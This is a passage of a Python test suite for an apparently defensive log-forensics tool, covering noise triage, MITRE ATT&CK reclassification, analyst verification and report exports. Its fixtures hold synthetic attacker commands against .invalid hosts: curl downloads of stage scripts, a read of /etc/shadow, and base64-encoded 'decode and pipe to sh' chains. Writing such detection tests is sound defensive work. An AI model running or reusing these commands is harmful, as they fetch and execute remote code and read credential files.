            return base64.b64encode(s.encode("utf-8")).decode("ascii")

        md_body = "# 数据库报告\n敏感内容\n"
        l3_cmd = f"printf '%s' '{_b64(md_body)}' | base64 -d > /test.md"
        l2_cmd = f"echo '{_b64(l3_cmd)}' | base64 -d | sh"
        outer = f"echo '{_b64(l2_cmd)}' | base64 -d | sh"

        with tempfile.TemporaryDirectory(prefix="mh_db_zh_rb_") as tmp:
            db_p = os.path.join(tmp, "zh.db")
            with trace_db.TraceGraphDB(db_p) as db:
                # Insert event directly with empty decoded_text (simulates pre-existing DB)
                db.conn.execute(
                    """
                    INSERT INTO events (fingerprint, ts, ts_epoch, host, source, file, line_no, text, decoded_text, manual, notes)
                    VALUES (?, ?, ?, ?, ?, ?, ?, ?, '', 0, '')
                    """,
                    ("fp_zh_1", "2026-12-13 10:00:00", 1797156000.0, "web01", "binlog", "bl.log", 1, outer),
                )
                db.conn.commit()

                rfiles = db.list_rebuilt_files(hosts=["web01"])
                self.assertEqual(len(rfiles), 1, rfiles)
                self.assertEqual(rfiles[0]["path"], "/test.md")
                self.assertFalse(rfiles[0]["is_binary"])
                self.assertIn("数据库报告", rfiles[0]["preview"])

                out_dir = os.path.join(tmp, "out")
                exp = db.export_rebuilt_files(out_dir, hosts=["web01"])
                self.assertEqual(exp["count"], 1)
                with open(os.path.join(out_dir, exp["files"][0]["exported_path"]), "r", encoding="utf-8") as fh:
                    self.assertEqual(fh.read(), md_body)

    def test_event_attributes_and_noise_triage_exclusion(self) -> None:
        import sqlite3

        with tempfile.TemporaryDirectory(prefix="mh_noise_") as tmp:
            # 1. Verify backwards-compatible migration on a legacy DB lacking triage columns
            legacy_db = os.path.join(tmp, "legacy.db")
            conn = sqlite3.connect(legacy_db)
            conn.execute(
                """
                CREATE TABLE events (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    fingerprint TEXT NOT NULL UNIQUE,
                    ts TEXT NOT NULL DEFAULT '',
                    ts_epoch REAL,
                    host TEXT NOT NULL DEFAULT '',
                    source TEXT NOT NULL DEFAULT '',
                    file TEXT NOT NULL DEFAULT '',
                    line_no INTEGER NOT NULL DEFAULT 0,
                    text TEXT NOT NULL,
                    decoded_text TEXT NOT NULL DEFAULT '',
                    manual INTEGER NOT NULL DEFAULT 0,
                    notes TEXT NOT NULL DEFAULT ''
                )
                """
            )
            conn.execute(
                "INSERT INTO events (fingerprint, ts, host, source, text) VALUES ('fp_leg', '2026-12-13 08:00:00', 'h1', 's1', 'curl https://leg.invalid/a')"
            )
            conn.commit()
            conn.close()
            with trace_db.TraceGraphDB(legacy_db) as ldb:
                cols = {str(r[1]) for r in ldb.conn.execute("PRAGMA table_info(events)").fetchall()}
                self.assertIn("triage_status", cols)
                self.assertIn("severity_override", cols)
                self.assertEqual(ldb.list_events()["events"][0]["triage_status"], "active")

            # 2. Full noise triage & event attribute editing flow
            db_p = os.path.join(tmp, "noise.db")
            log_p = os.path.join(tmp, "noise.log")
            with open(log_p, "w", encoding="utf-8") as fh:
                fh.write("2026-12-13 09:00:00 curl -s https://bad-c2.invalid/stage -o /tmp/s.sh\n")
                fh.write("2026-12-13 09:01:00 curl -s https://noisy-fp.invalid/health -o /tmp/noise.txt\n")
                fh.write("2026-12-13 09:02:00 echo 'noisy_data' > /tmp/noise_drop.md\n")
                fh.write("2026-12-13 09:03:00 echo 'real_data' > /tmp/real_drop.md\n")

            env = os.environ.copy()
            env["PYTHONPATH"] = _SRC_DIR
            p = subprocess.run(
                [sys.executable, "-B", "-m", "motlhala", "trace", "--db", db_p, f"web01:sh={log_p}"],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p.returncode, 0, p.stderr)

            with trace_db.TraceGraphDB(db_p) as db:
                all_evs = db.list_events(include_noise=True)["events"]
                ev_bad = next(e for e in all_evs if "bad-c2.invalid" in e["text"])
                ev_noisy_ioc = next(e for e in all_evs if "noisy-fp.invalid" in e["text"])
                ev_noisy_rb = next(e for e in all_evs if "noise_drop.md" in e["text"])

                # Update attributes on real event
                upd = db.update_event_attributes(
                    ev_bad["id"],
                    triage_status="confirmed",
                    severity_override="critical",
                    host="web01-prod",
                    source="edr-verified",
                    notes="Confirmed beacon",
                )
                self.assertEqual(upd["event"]["triage_status"], "confirmed")
                self.assertEqual(upd["event"]["severity"], "critical")
                self.assertEqual(upd["event"]["host"], "web01-prod")
                self.assertEqual(upd["event"]["source"], "edr-verified")
                self.assertEqual(upd["event"]["notes"], "Confirmed beacon")

                # Bulk mark noisy events
                res_t = db.set_events_triage([ev_noisy_ioc["id"], ev_noisy_rb["id"]], "noise")
                self.assertEqual(res_t["updated"], 2)

                s = db.get_graph_summary()
                self.assertEqual(s["events"], 2)
                self.assertEqual(s["noise_count"], 2)
                self.assertEqual(db.list_events()["total"], 2)
                self.assertEqual(db.list_events(include_noise=True)["total"], 4)

                # IOC export excludes noise by default, includes with include_noise=True
                ioc_clean = os.path.join(tmp, "ioc_clean.csv")
                db.export_iocs_csv(["fqdn"], ioc_clean)
                with open(ioc_clean, encoding="utf-8", newline="") as fh:
                    vals_c = {r["ioc_value"].lower() for r in csv.DictReader(fh)}
                self.assertEqual(vals_c, {"bad-c2.invalid"})

                ioc_all = os.path.join(tmp, "ioc_all.csv")
                db.export_iocs_csv(["fqdn"], ioc_all, include_noise=True)
                with open(ioc_all, encoding="utf-8", newline="") as fh:
                    vals_a = {r["ioc_value"].lower() for r in csv.DictReader(fh)}
                self.assertEqual(vals_a, {"bad-c2.invalid", "noisy-fp.invalid"})

                # File rebuilds exclude noise by default, include with include_noise=True
                rb_clean = {f["path"] for f in db.list_rebuilt_files()}
                self.assertEqual(rb_clean, {"/tmp/real_drop.md"})
                rb_all = {f["path"] for f in db.list_rebuilt_files(include_noise=True)}
                self.assertEqual(rb_all, {"/tmp/real_drop.md", "/tmp/noise_drop.md"})

                # export_report & export_extract exclude noise by default
                rep_clean = db.export_report()
                self.assertEqual(rep_clean.events_scanned, 2)
                ext_json = os.path.join(tmp, "ext_clean.json")
                db.export_extract(scope="pinned", fmt="json", out_path=ext_json, event_ids=[ev_bad["id"], ev_noisy_ioc["id"]])
                with open(ext_json, encoding="utf-8") as fh:
                    ext_data = json.load(fh)
                self.assertEqual(len(ext_data["steps"]), 1)
                self.assertIn("bad-c2.invalid", ext_data["steps"][0]["text"])

            # 3. CLI --unmark-noise / --mark-noise / --include-noise & RPC update_event / set_events_triage
            p_un = subprocess.run(
                [sys.executable, "-B", "-m", "motlhala", "trace", "--db", db_p, "--unmark-noise", str(ev_noisy_ioc["id"])],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_un.returncode, 0, p_un.stderr)
            p_mk = subprocess.run(
                [sys.executable, "-B", "-m", "motlhala", "trace", "--db", db_p, "--mark-noise", str(ev_noisy_ioc["id"])],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_mk.returncode, 0, p_mk.stderr)

            reqs = [
                {"id": 1, "method": "update_event", "params": {"event_id": ev_bad["id"], "notes": "Updated via RPC"}},
                {"id": 2, "method": "set_events_triage", "params": {"event_ids": [ev_noisy_ioc["id"]], "triage_status": "active"}},
                {"id": 3, "method": "summary"},
            ]
            p_rpc = subprocess.run(
                [sys.executable, "-B", "-m", "motlhala", "trace", "--db", db_p, "--_rpc"],
                input="\n".join(json.dumps(r) for r in reqs) + "\n",
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_rpc.returncode, 0, p_rpc.stderr)
            resps = [json.loads(ln) for ln in p_rpc.stdout.splitlines() if ln.strip()]
            self.assertTrue(all(r["ok"] for r in resps), resps)
            self.assertEqual(resps[0]["result"]["event"]["notes"], "Updated via RPC")
            self.assertEqual(resps[1]["result"]["updated"], 1)
            self.assertEqual(resps[2]["result"]["noise_count"], 1)

    def test_event_mitre_marker_override_and_catalog(self) -> None:
        import sqlite3
        from motlhala import mitre_attack

        # 1. Catalog includes T1518.001 & tactic_to_category mapping
        cat = mitre_attack.list_attack_catalog()
        t1518 = next(c for c in cat if c["id"] == "T1518.001")
        self.assertEqual(t1518["name"], "Security Software Discovery")
        self.assertEqual(t1518["tactic"], "Discovery")
        self.assertEqual(mitre_attack.tactic_to_category("Discovery"), "discovery")
        with self.assertRaises(ValueError):
            mitre_attack.parse_attack_override("NOT_A_TECH")

        with tempfile.TemporaryDirectory(prefix="mh_mitre_ov_") as tmp:
            # 2. Legacy DB migration adds mitre_override column
            leg_db = os.path.join(tmp, "legacy_ov.db")
            conn = sqlite3.connect(leg_db)
            conn.execute(
                """
                CREATE TABLE events (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    fingerprint TEXT NOT NULL UNIQUE,
                    ts TEXT NOT NULL DEFAULT '',
                    ts_epoch REAL,
                    host TEXT NOT NULL DEFAULT '',
                    source TEXT NOT NULL DEFAULT '',
                    file TEXT NOT NULL DEFAULT '',
                    line_no INTEGER NOT NULL DEFAULT 0,
                    text TEXT NOT NULL,
                    decoded_text TEXT NOT NULL DEFAULT '',
                    manual INTEGER NOT NULL DEFAULT 0,
                    notes TEXT NOT NULL DEFAULT '',
                    triage_status TEXT NOT NULL DEFAULT 'active',
                    severity_override TEXT NOT NULL DEFAULT ''
                )
                """
            )
            conn.commit()
            conn.close()
            with trace_db.TraceGraphDB(leg_db) as ldb:
                cols = {str(r[1]) for r in ldb.conn.execute("PRAGMA table_info(events)").fetchall()}
                self.assertIn("mitre_override", cols)

            # 3. Reclassify a Credential Access rule hit as Defense Enumeration (T1518.001)
            db_p = os.path.join(tmp, "marker.db")
            log_p = os.path.join(tmp, "marker.log")
            with open(log_p, "w", encoding="utf-8") as fh:
                fh.write("2026-12-13 09:00:00 cat /etc/shadow\n")
                fh.write("2026-12-13 09:01:00 curl -s https://dl.invalid/a -o /tmp/a\n")

            env = os.environ.copy()
            env["PYTHONPATH"] = _SRC_DIR
            p = subprocess.run(
                [sys.executable, "-B", "-m", "motlhala", "trace", "--db", db_p, f"srv01:sh={log_p}"],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p.returncode, 0, p.stderr)

            with trace_db.TraceGraphDB(db_p) as db:
                evs = db.list_events()["events"]
                ev_sh = next(e for e in evs if "/etc/shadow" in e["text"])
                eid = ev_sh["id"]

                # Initially matched Credential Access
                self.assertIn("Credential Access", ev_sh["mitre_tactics"])
                det_ov = db.update_event_attributes(eid, mitre_override="T1518.001")
                self.assertEqual(det_ov["event"]["mitre_override"], "T1518.001")
                self.assertEqual(det_ov["event"]["rule_name"], "Security Software Discovery")
                self.assertEqual(det_ov["event"]["category"], "discovery")
                self.assertTrue(all(f.get("overridden") for f in det_ov["findings"]))

                # list_events reflects override and filters move from Credential Access -> Discovery
                ev_after = next(e for e in db.list_events()["events"] if e["id"] == eid)
                self.assertEqual(ev_after["rule_name"], "Security Software Discovery")
                self.assertEqual(ev_after["mitre_techniques"], "T1518.001")
                self.assertEqual(db.list_events(mitre_filter="Credential Access")["total"], 0)
                self.assertEqual(db.list_events(mitre_filter="Discovery")["total"], 1)
                self.assertEqual(db.list_events(mitre_filter="T1518.001")["total"], 1)

                # MITRE breakdown drops Credential Access and counts T1518.001 under Discovery
                mb = db.get_mitre_breakdown()
                tac_names = {t["tactic"] for t in mb["tactics"]}
                tech_ids = {t["id"] for t in mb["techniques"]}
                self.assertNotIn("Credential Access", tac_names)
                self.assertIn("Discovery", tac_names)
                self.assertIn("T1518.001", tech_ids)

                # cred_access IOC export no longer emits the reclassified event as a cred_access rule hit
                ca_csv = os.path.join(tmp, "ca.csv")
                db.export_iocs_csv(["cred_access"], ca_csv)
                with open(ca_csv, encoding="utf-8", newline="") as fh:
                    ca_rows = list(csv.DictReader(fh))
                self.assertFalse(any("shadow" in r["ioc_value"].lower() for r in ca_rows), ca_rows)

                # Clear override restores auto-detected Credential Access classification
                det_clr = db.update_event_attributes(eid, mitre_override="")
                self.assertEqual(det_clr["event"]["mitre_override"], "")
                self.assertIn("Credential Access", det_clr["event"]["mitre_tactics"])

            # 4. CLI --set-mitre & RPC mitre_catalog + update_event
            p_set = subprocess.run(
                [sys.executable, "-B", "-m", "motlhala", "trace", "--db", db_p, "--set-mitre", f"{eid}=T1518.001"],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_set.returncode, 0, p_set.stderr)
            reqs = [
                {"id": 1, "method": "mitre_catalog"},
                {"id": 2, "method": "event_detail", "params": {"event_id": eid}},
                {"id": 3, "method": "update_event", "params": {"event_id": eid, "mitre_override": ""}},
            ]
            p_rpc = subprocess.run(
                [sys.executable, "-B", "-m", "motlhala", "trace", "--db", db_p, "--_rpc"],
                input="\n".join(json.dumps(r) for r in reqs) + "\n",
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_rpc.returncode, 0, p_rpc.stderr)
            resps = [json.loads(ln) for ln in p_rpc.stdout.splitlines() if ln.strip()]
            self.assertTrue(all(r["ok"] for r in resps), resps)
            self.assertTrue(any(it["id"] == "T1518.001" for it in resps[0]["result"]))
            self.assertEqual(resps[1]["result"]["event"]["mitre_override"], "T1518.001")
            self.assertEqual(resps[2]["result"]["event"]["mitre_override"], "")

    def test_analyst_verified_tracking_exports_and_cli(self) -> None:
        import shutil
        import sqlite3
        from motlhala import trace_report

        with tempfile.TemporaryDirectory(prefix="mh_verified_") as tmp:
            # 1. Legacy DB migration adds verified + verified_at
            leg_db = os.path.join(tmp, "legacy_ver.db")
            conn = sqlite3.connect(leg_db)
            conn.execute(
                """
                CREATE TABLE events (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    fingerprint TEXT NOT NULL UNIQUE,
                    ts TEXT NOT NULL DEFAULT '',
                    ts_epoch REAL,
                    host TEXT NOT NULL DEFAULT '',
                    source TEXT NOT NULL DEFAULT '',
                    file TEXT NOT NULL DEFAULT '',
                    line_no INTEGER NOT NULL DEFAULT 0,
                    text TEXT NOT NULL,
                    decoded_text TEXT NOT NULL DEFAULT '',
                    manual INTEGER NOT NULL DEFAULT 0,
                    notes TEXT NOT NULL DEFAULT ''
                )
                """
            )
            conn.commit()
            conn.close()
            with trace_db.TraceGraphDB(leg_db) as ldb:
                cols = {str(r[1]) for r in ldb.conn.execute("PRAGMA table_info(events)").fetchall()}
                self.assertIn("verified", cols)
                self.assertIn("verified_at", cols)

            # 2. Ingest two events; override marker on one (auto-verifies), leave other automated
            db_p = os.path.join(tmp, "ver.db")
            log_p = os.path.join(tmp, "ver.log")
            with open(log_p, "w", encoding="utf-8") as fh:
                fh.write("2026-12-13 09:00:00 curl -s https://ver.invalid/a -o /tmp/a\n")
                fh.write("2026-12-13 09:01:00 curl -s https://auto.invalid/b -o /tmp/b\n")

            env = os.environ.copy()
            env["PYTHONPATH"] = _SRC_DIR
            p = subprocess.run(
                [sys.executable, "-B", "-m", "motlhala", "trace", "--db", db_p, f"srv01:sh={log_p}"],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p.returncode, 0, p.stderr)

            with trace_db.TraceGraphDB(db_p) as db:
                evs = db.list_events()["events"]
                ev_ver = next(e for e in evs if "ver.invalid" in e["text"])
                ev_auto = next(e for e in evs if "auto.invalid" in e["text"])
                self.assertFalse(ev_ver["verified"])

                det_ov = db.update_event_attributes(ev_ver["id"], mitre_override="T1518.001")
                self.assertTrue(det_ov["event"]["verified"])
                self.assertTrue(det_ov["event"]["verified_at"])

                self.assertEqual(db.get_graph_summary()["verified_count"], 1)
                self.assertEqual(db.list_events(verified_only=True)["total"], 1)
                mb = db.get_mitre_breakdown()
                self.assertEqual(mb["total_verified"], 1)
                t_ov = next(t for t in mb["techniques"] if t["id"] == "T1518.001")
                self.assertEqual(t_ov["verified_events"], 1)

                # IOC export verified_only + attribution column
                ioc_all = os.path.join(tmp, "ioc_all.csv")
                db.export_iocs_csv(["fqdn"], ioc_all)
                with open(ioc_all, encoding="utf-8", newline="") as fh:
                    attr_map = {r["ioc_value"]: r["attribution"] for r in csv.DictReader(fh)}
                self.assertEqual(attr_map["ver.invalid"], "analyst_verified")
                self.assertEqual(attr_map["auto.invalid"], "automated")

                ioc_v = os.path.join(tmp, "ioc_v.csv")
                db.export_iocs_csv(["fqdn"], ioc_v, verified_only=True)
                with open(ioc_v, encoding="utf-8", newline="") as fh:
                    v_vals = {r["ioc_value"] for r in csv.DictReader(fh)}
                self.assertEqual(v_vals, {"ver.invalid"})

                # Trace CSV & Typst extract carry attribution / VERIFIED pill
                rep_v = db.export_report(verified_only=True)
                self.assertEqual(rep_v.events_scanned, 1)
                rep_csv = os.path.join(tmp, "rep_v.csv")
                trace_report.write_trace_csv(rep_v, rep_csv)
                with open(rep_csv, encoding="utf-8", newline="") as fh:
                    rrows = list(csv.DictReader(fh))
                self.assertEqual(rrows[0]["attribution"], "analyst_verified")

                ext_typ = os.path.join(tmp, "ext_v.typ")
                db.export_extract(scope="pinned", fmt="typst", out_path=ext_typ, event_ids=[ev_ver["id"], ev_auto["id"]])
                with open(ext_typ, encoding="utf-8") as fh:
                    typ_src = fh.read()
                self.assertIn("verified: true", typ_src)
                self.assertIn("verified: false", typ_src)
                if shutil.which("typst"):
                    ok, msg = trace_report.compile_typst_file(ext_typ, "pdf")
                    self.assertTrue(ok, msg)

                # Resetting mitre_override="" clears auto-verified flag
                det_clr = db.update_event_attributes(ev_ver["id"], mitre_override="")
                self.assertFalse(det_clr["event"]["verified"])
                self.assertEqual(det_clr["event"]["verified_at"], "")

                # Explicit set_events_verified marks automated match without changing its rule
                res_sv = db.set_events_verified([ev_auto["id"]], True)
                self.assertEqual(res_sv["updated"], 1)
                self.assertEqual(db.list_events(verified_only=True)["total"], 1)

            # 3. CLI --unverify / --verify / --verified-only & RPC set_events_verified
            p_un = subprocess.run(
                [sys.executable, "-B", "-m", "motlhala", "trace", "--db", db_p, "--unverify", str(ev_auto["id"])],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_un.returncode, 0, p_un.stderr)
            p_vf = subprocess.run(
                [sys.executable, "-B", "-m", "motlhala", "trace", "--db", db_p, "--verify", str(ev_ver["id"])],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_vf.returncode, 0, p_vf.stderr)
            cli_v_csv = os.path.join(tmp, "cli_v.csv")
            p_vo = subprocess.run(
                [sys.executable, "-B", "-m", "motlhala", "trace", "--db", db_p, "--verified-only", "--extract", "fqdn", "--extract-out", cli_v_csv],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_vo.returncode, 0, p_vo.stderr)
            with open(cli_v_csv, encoding="utf-8", newline="") as fh:
                self.assertEqual({r["ioc_value"] for r in csv.DictReader(fh)}, {"ver.invalid"})

            reqs = [
                {"id": 1, "method": "set_events_verified", "params": {"event_ids": [ev_auto["id"]], "verified": True}},
                {"id": 2, "method": "summary"},
            ]
            p_rpc = subprocess.run(
                [sys.executable, "-B", "-m", "motlhala", "trace", "--db", db_p, "--_rpc"],
                input="\n".join(json.dumps(r) for r in reqs) + "\n",
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_rpc.returncode, 0, p_rpc.stderr)
            resps = [json.loads(ln) for ln in p_rpc.stdout.splitlines() if ln.strip()]
            self.assertTrue(all(r["ok"] for r in resps), resps)
            self.assertEqual(resps[1]["result"]["verified_count"], 2)

    def test_extract_direct_pdf_and_content_granularity_toggles(self) -> None:
        import shutil
        from unittest import mock

        with tempfile.TemporaryDirectory(prefix="mh_ext_pdf_") as tmp:
            db_p = os.path.join(tmp, "ext_pdf.db")
            log_p = os.path.join(tmp, "ext_pdf.log")
            b64_payload = "Y3VybCBodHRwczovL2MyLmludmFsaWQvc3RhZ2Uuc2ggLW8gL3RtcC9zdGFnZS5zaA=="
            with open(log_p, "w", encoding="utf-8") as fh:
                fh.write(f"2026-12-14 08:00:00 echo {b64_payload} | base64 -d | sh\n")
                fh.write("2026-12-14 08:01:00 curl https://c2.invalid/beacon\n")

            env = dict(os.environ)
            env["PYTHONPATH"] = _SRC_DIR
            p_ing = subprocess.run(
                [sys.executable, "-B", "-m", "motlhala", "trace", log_p, "--db", db_p, "--host", "web01", "--no-progress"],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_ing.returncode, 0, p_ing.stderr)

            with trace_db.TraceGraphDB(db_p) as db:
                evs = db.list_events()["events"]
                self.assertEqual(len(evs), 2)
                e1, e2 = evs[0]["id"], evs[1]["id"]
                db.update_event_attributes(e1, notes="Confirmed dropper stage", verified=True)
                db.update_event_attributes(e2, notes="Follow-on C2 beacon", verified=False)

                # Typst granularity toggles
                typ_no_tbl = os.path.join(tmp, "no_table.typ")
                db.export_extract(
                    scope="leadup", fmt="typst", out_path=typ_no_tbl, event_id=e2,
                    include_cards=True, include_table=False, include_decoded=True, include_mitre=True, include_notes=True,
                )
                with open(typ_no_tbl, encoding="utf-8") as fh:
                    src_nt = fh.read()
                self.assertIn("== Chronological Trace", src_nt)
                self.assertNotIn("== Copyable Evidence Table", src_nt)
                self.assertIn("[B64 DECODED]", src_nt)
                self.assertIn("Confirmed dropper stage", src_nt)

                typ_min = os.path.join(tmp, "minimal.typ")
                db.export_extract(
                    scope="leadup", fmt="typst", out_path=typ_min, event_id=e2,
                    include_cards=False, include_table=False, include_decoded=False, include_mitre=False, include_notes=False,
                )
                with open(typ_min, encoding="utf-8") as fh:
                    src_min = fh.read()
                self.assertNotIn("== Chronological Trace", src_min)
                self.assertNotIn("== Copyable Evidence Table", src_min)
                self.assertIn("Summary only", src_min)

                # Markdown cards-only vs table-only
                md_cards = os.path.join(tmp, "cards.md")
                db.export_extract(
                    scope="leadup", fmt="md", out_path=md_cards, event_id=e2,
                    include_cards=True, include_table=False, include_decoded=False, include_mitre=False, include_notes=True,
                )
                with open(md_cards, encoding="utf-8") as fh:
                    md_c = fh.read()
                self.assertIn("## Chronological Trace", md_c)
                self.assertNotIn("| Timestamp |", md_c)
                self.assertNotIn("Decoded Base64", md_c)
                self.assertNotIn("MITRE ATT&CK", md_c)
                self.assertIn("Confirmed dropper stage", md_c)

                # CSV & JSON respect include_decoded=False, include_mitre=False, include_notes=False
                csv_clean = os.path.join(tmp, "clean.csv")
                db.export_extract(
                    scope="pinned", fmt="csv", out_path=csv_clean, event_ids=[e1, e2],
                    include_decoded=False, include_mitre=False, include_notes=False,
                )
                with open(csv_clean, encoding="utf-8", newline="") as fh:
                    crows = list(csv.DictReader(fh))
                self.assertEqual(len(crows), 2)
                for cr in crows:
                    self.assertEqual(cr["decoded_text"], "")
                    self.assertEqual(cr["mitre_techniques"], "")
                    self.assertEqual(cr["mitre_tactics"], "")
                    self.assertEqual(cr["mitre_urls"], "")
                    self.assertEqual(cr["notes"], "")

                json_clean = os.path.join(tmp, "clean.json")
                db.export_extract(
                    scope="pinned", fmt="json", out_path=json_clean, event_ids=[e1, e2],
                    include_decoded=False, include_mitre=False, include_notes=False,
                )
                with open(json_clean, encoding="utf-8") as fh:
                    jdata = json.load(fh)
                for st in jdata["steps"]:
                    self.assertNotIn("decoded_text", st)
                    self.assertNotIn("mitre_techniques", st)
                    self.assertNotIn("mitre_attack", st)
                    self.assertNotIn("notes", st)

                # verified_only filters leadup extract
                json_ver = os.path.join(tmp, "ver_only.json")
                db.export_extract(scope="leadup", fmt="json", out_path=json_ver, event_id=e2, verified_only=True)
                with open(json_ver, encoding="utf-8") as fh:
                    jv = json.load(fh)
                self.assertEqual(jv["count"], 1)
                self.assertEqual(jv["steps"][0]["event_id"], e1)

                # case scope CSV & JSON respect include_mitre=False
                case_no_mitre_csv = os.path.join(tmp, "case_no_mitre.csv")
                db.export_extract(scope="case", fmt="csv", out_path=case_no_mitre_csv, include_mitre=False)
                with open(case_no_mitre_csv, encoding="utf-8", newline="") as fh:
                    cm_rows = list(csv.DictReader(fh))
                self.assertTrue(cm_rows)
                for cr in cm_rows:
                    self.assertEqual(cr["mitre_tactics"], "")
                    self.assertEqual(cr["mitre_techniques"], "")
                    self.assertEqual(cr["mitre_urls"], "")

                case_no_mitre_json = os.path.join(tmp, "case_no_mitre.json")
                db.export_extract(scope="case", fmt="json", out_path=case_no_mitre_json, include_mitre=False)
                with open(case_no_mitre_json, encoding="utf-8") as fh:
                    jm = json.load(fh)
                self.assertNotIn("mitre_summary", jm)
                for fd in jm["findings"]:
                    self.assertNotIn("mitre_attack", fd)
                for ch in jm["chains"]:
                    for nd in ch["nodes"]:
                        self.assertNotIn("mitre_attack", nd)

                # Missing typst binary yields clear ValueError
                missing_pdf = os.path.join(tmp, "missing.pdf")
                with mock.patch("shutil.which", return_value=None):
                    with self.assertRaises(ValueError) as ctx:
                        db.export_extract(scope="leadup", fmt="pdf", out_path=missing_pdf, event_id=e2)
                self.assertIn("typst binary not found", str(ctx.exception))

                # Real direct PDF compilation (leadup, minimal, and case scopes)
                if shutil.which("typst"):
                    pdf_dir = os.path.join(tmp, "pdfs")
                    pdf_leadup = os.path.join(pdf_dir, "leadup.pdf")
                    pdf_min = os.path.join(pdf_dir, "min.pdf")
                    pdf_case = os.path.join(pdf_dir, "case.pdf")

                    db.export_extract(
                        scope="leadup", fmt="pdf", out_path=pdf_leadup, event_id=e2,
                        include_cards=True, include_table=False, include_decoded=True, include_mitre=True, include_notes=True,
                    )
                    db.export_extract(
                        scope="leadup", fmt="pdf", out_path=pdf_min, event_id=e2,
                        include_cards=False, include_table=False,
                    )
                    db.export_extract(
                        scope="case", fmt="pdf", out_path=pdf_case,
                        include_cards=True, include_table=False, include_decoded=True, include_mitre=True, include_notes=True,
                    )
                    for pp in (pdf_leadup, pdf_min, pdf_case):
                        self.assertTrue(os.path.isfile(pp), pp)
                        with open(pp, "rb") as fh:
                            self.assertTrue(fh.read(5).startswith(b"%PDF-"), pp)
                    # No stray .typ files left behind in pdf_dir
                    self.assertEqual(sorted(os.listdir(pdf_dir)), ["case.pdf", "leadup.pdf", "min.pdf"])

            # RPC export_extract round-trip with granularity flags
            rpc_out = os.path.join(tmp, "rpc_out.pdf" if shutil.which("typst") else "rpc_out.typ")
            rpc_fmt = "pdf" if shutil.which("typst") else "typst"
            reqs = [
                {
                    "id": 1,
                    "method": "export_extract",
                    "params": {
                        "scope": "leadup",
                        "format": rpc_fmt,
                        "path": rpc_out,
                        "event_id": e2,
                        "include_cards": True,
                        "include_table": False,
                        "include_decoded": True,
                        "include_mitre": False,
                        "include_notes": True,
                    },
                }
            ]
            p_rpc = subprocess.run(
                [sys.executable, "-B", "-m", "motlhala", "trace", "--db", db_p, "--_rpc"],
                input="\n".join(json.dumps(r) for r in reqs) + "\n",
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_rpc.returncode, 0, p_rpc.stderr)
            resps = [json.loads(ln) for ln in p_rpc.stdout.splitlines() if ln.strip()]
            self.assertTrue(resps and resps[0]["ok"], resps)
            self.assertTrue(os.path.isfile(rpc_out))

    def test_csv_column_selection_and_ordering_db_rpc_and_cli(self) -> None:
        # 1. Unit tests for resolve_csv_columns
        self.assertEqual(
            trace_report.resolve_csv_columns(trace_report.EXTRACT_CSV_COLUMNS, ["event_text", "TS,host", "ts"]),
            ("event_text", "ts", "host"),
        )
        self.assertEqual(
            trace_report.resolve_csv_columns(trace_report.CSV_COLUMNS, None),
            trace_report.CSV_COLUMNS,
        )
        with self.assertRaises(ValueError) as ctx:
            trace_report.resolve_csv_columns(trace_report.CSV_COLUMNS, ["ts", "bogus_col"])
        self.assertIn("bogus_col", str(ctx.exception))

        with tempfile.TemporaryDirectory(prefix="mh_csv_cols_") as tmp:
            db_p = os.path.join(tmp, "cols.db")
            log_p = os.path.join(tmp, "cols.log")
            with open(log_p, "w", encoding="utf-8") as fh:
                fh.write("2026-12-14 08:00:00 curl https://c2.invalid/stage.sh -o /tmp/stage.sh\n")

            env = dict(os.environ)
            env["PYTHONPATH"] = _SRC_DIR
            p_ing = subprocess.run(
                [sys.executable, "-B", "-m", "motlhala", "trace", log_p, "--db", db_p, "--host", "web01", "--no-progress"],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_ing.returncode, 0, p_ing.stderr)

            with trace_db.TraceGraphDB(db_p) as db:
                eid = db.list_events()["events"][0]["id"]

                # Lead-up extract CSV with custom ordered subset
                ext_csv = os.path.join(tmp, "ext_custom.csv")
                db.export_extract(
                    scope="leadup", fmt="csv", out_path=ext_csv, event_id=eid,
                    csv_columns=["event_text", "ts", "host"],
                )
                with open(ext_csv, encoding="utf-8", newline="") as fh:
                    hdr = next(csv.reader(fh))
                self.assertEqual(hdr, ["event_text", "ts", "host"])

                # Case CSV with custom ordered subset
                case_csv = os.path.join(tmp, "case_custom.csv")
                db.export_extract(
                    scope="case", fmt="csv", out_path=case_csv,
                    csv_columns=["severity", "hostname", "rule_id"],
                )
                with open(case_csv, encoding="utf-8", newline="") as fh:
                    hdr_c = next(csv.reader(fh))
                self.assertEqual(hdr_c, ["severity", "hostname", "rule_id"])

                # IOC CSV (normal & unique) with custom ordered subset
                ioc_csv = os.path.join(tmp, "ioc_custom.csv")
                db.export_iocs_csv(["fqdn"], ioc_csv, csv_columns=["ioc_value", "ts", "source_host"])
                with open(ioc_csv, encoding="utf-8", newline="") as fh:
                    rows_i = list(csv.reader(fh))
                self.assertEqual(rows_i[0], ["ioc_value", "ts", "source_host"])
                self.assertEqual(rows_i[1][0], "c2.invalid")
                self.assertEqual(rows_i[1][2], "web01")

                ioc_u_csv = os.path.join(tmp, "ioc_u_custom.csv")
                db.export_iocs_csv(["fqdn"], ioc_u_csv, unique=True, csv_columns=["hit_count", "ioc_value"])
                with open(ioc_u_csv, encoding="utf-8", newline="") as fh:
                    rows_u = list(csv.reader(fh))
                self.assertEqual(rows_u[0], ["hit_count", "ioc_value"])
                self.assertEqual(rows_u[1][1], "c2.invalid")

            # RPC csv_columns + export_extract / export_iocs
            rpc_ext = os.path.join(tmp, "rpc_ext.csv")
